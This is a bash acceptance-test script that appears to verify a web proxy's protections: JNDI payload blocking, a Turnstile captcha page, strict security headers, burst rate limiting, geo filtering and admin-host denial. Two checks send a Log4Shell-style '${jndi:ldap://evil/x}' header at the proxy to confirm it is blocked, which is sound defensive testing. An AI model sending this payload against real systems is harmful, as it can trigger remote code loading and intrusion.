#!/usr/bin/env bash
source "$(dirname "$0")/lib.sh"
check=$1; shift || true
BODYFILE=$LOGS/pubfetch-body.txt; CODE=""
pubfetch() { local out; out=$(pubcurl "$@" -w '\nHTTPCODE:%{http_code}' || true); CODE=${out##*HTTPCODE:}; printf '%s' "${out%HTTPCODE:*}" > "$BODYFILE"; }
H=${T27_HOST:-t27.acceptance.test}
case $check in
  net-up) net_up; pass "test network attached" ;;
  net-down) net_down; pass "test network removed" ;;
  upstream) upstream_up; pass "upstream httpd on 18099" ;;
  expect)
    want=$1; shift; pubfetch "$H" -H 'X-Api-Version: ${jndi:ldap://evil/x}' "$@" http://198.18.22.2:80/
    [[ $CODE == "$want" ]] && pass "JNDI payload -> $CODE (expected $want)" || fail "JNDI payload -> $CODE (expected $want): $(head -c 300 "$BODYFILE")" ;;
  benign) want=$1; shift; pubfetch "$H" "$@" http://198.18.22.2:80/
    [[ $CODE == "$want" ]] && pass "benign request -> $CODE (expected $want)" || fail "benign request -> $CODE (expected $want): $(head -c 300 "$BODYFILE")" ;;
  captcha-page) pubfetch "$H" -H 'X-Api-Version: ${jndi:ldap://evil/x}' http://198.18.22.2:80/; cp "$BODYFILE" "$LOGS/captcha-page.html"
    grep -qi 'turnstile' "$BODYFILE" && grep -q '1x00000000000000000000AA' "$BODYFILE" && pass "captcha page served (HTTP $CODE, Turnstile widget with the test site key)" || fail "no captcha page (HTTP $CODE): $(head -c 400 "$BODYFILE")" ;;
  strict-headers) hostcurl -D "$LOGS/strict-headers.txt" -o /dev/null -H "Host: $H" http://127.0.0.1:18080/
    for h in 'content-security-policy: default-src' 'permissions-policy: camera=()' 'cross-origin-opener-policy: same-origin' 'x-content-type-options: nosniff'; do grep -qi "^$h" "$LOGS/strict-headers.txt" || fail "missing header $h"; done; pass "strict header preset present" ;;
  burst) codes=$(for i in $(seq 1 20); do curl -s -o /dev/null -w '%{http_code}\n' -H "Host: $H" http://127.0.0.1:18080/ & done; wait)
    n429=$(printf '%s\n' "$codes" | grep -c '^429' || true); n200=$(printf '%s\n' "$codes" | grep -c '^200' || true)
    (( n429 > 0 && n200 > 0 )) && pass "strict rate limit: $n200 x 200, $n429 x 429 in a burst of 20" || fail "burst gave $n200 x 200, $n429 x 429" ;;
  geo)
    pubfetch "$H" -H "X-Forwarded-For: $1" http://198.18.22.2:80/
    [[ $CODE == "$2" ]] && pass "geo: XFF $1 -> $CODE (expected $2)" || fail "geo: XFF $1 -> $CODE (expected $2): $(head -c 200 "$BODYFILE")" ;;
  admin-denied) pubfetch admin.test -k --resolve admin.test:443:198.18.22.2 https://admin.test:443/login
    [[ $CODE == 403 ]] && pass "admin host denies a non-allowlisted client (403)" || fail "admin host from the test network -> $CODE" ;;
  admin-headers) hostcurl -k -D "$LOGS/admin-headers.txt" -o "$LOGS/admin-page.html" --resolve admin.test:18443:127.0.0.1 https://admin.test:18443/login
    grep -q '<app-root' "$LOGS/admin-page.html" && grep -qi '^content-security-policy: .*nonce-' "$LOGS/admin-headers.txt" && grep -qi "^x-frame-options: DENY" "$LOGS/admin-headers.txt" && pass "admin host over TLS serves the UI with a single nonce CSP" || fail "admin host TLS page: $(head -c 300 "$LOGS/admin-headers.txt")" ;;
  *) fail "unknown check $check" ;;
esac
